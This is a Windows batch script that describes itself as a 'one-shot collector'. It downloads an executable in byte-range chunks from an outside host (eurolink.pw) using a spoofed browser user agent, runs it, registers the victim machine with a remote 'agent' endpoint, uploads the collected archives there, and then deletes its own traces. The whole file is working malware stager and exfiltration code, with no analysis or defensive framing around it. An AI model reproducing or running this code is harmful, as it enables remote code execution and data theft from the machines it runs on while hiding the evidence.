@echo off
setlocal EnableDelayedExpansion
rem tonly-style one-shot collector: range-download upd.exe, run --oneshot, upload archives. No PS, no persistence.
set "TEMP=%SystemRoot%\Temp"
set "TMP=%SystemRoot%\Temp"
set "U=https://eurolink.pw"
set "D=u/7d31a2f9/upd.exe"
set "A=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
set "S=%TEMP%\s%RANDOM%%RANDOM%.exe"
del "%S%" 2>nul
curl -s --max-time 45 -A "%A%" -r 0-238655 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 238656-477311 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 477312-715967 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 715968-954623 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 954624-1193279 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 1193280-1431935 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 1431936-1670591 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 1670592-1909247 %U%/%D% >> "%S%"
for %%F in ("%S%") do if %%~zF LSS 1527398 exit /b 1
start /wait "" "%S%" --oneshot
set "M=%TEMP%\a.meta"
set "I=%TEMP%\a.id"
if not exist "%I%" goto :clean
for /f "tokens=1,2 delims=|" %%x in (%I%) do set "AID=%%x" & set "AHOST=%%y"
curl -s --max-time 30 -F "id=%AID%" -F "host=%AHOST%" -F "pad=x" %U%/api/agent/register >nul 2>&1
if not exist "%M%" goto :clean
for /f "tokens=1-4 delims=|" %%a in (%M%) do (
  curl -s --max-time 90 -F "id=%AID%" -F "host=%AHOST%" -F "kind=%%a" -F "task=%%b" -F "sig=%%d" -F "fname=%%c" -F "f=@%TEMP%\%%c" %U%/api/self/oneshot
)
:clean
del /q "%S%" 2>nul
del /q "%M%" 2>nul
del /q "%I%" 2>nul
del /q "%TEMP%\a.*.zip" 2>nul
endlocal
exit /b 0
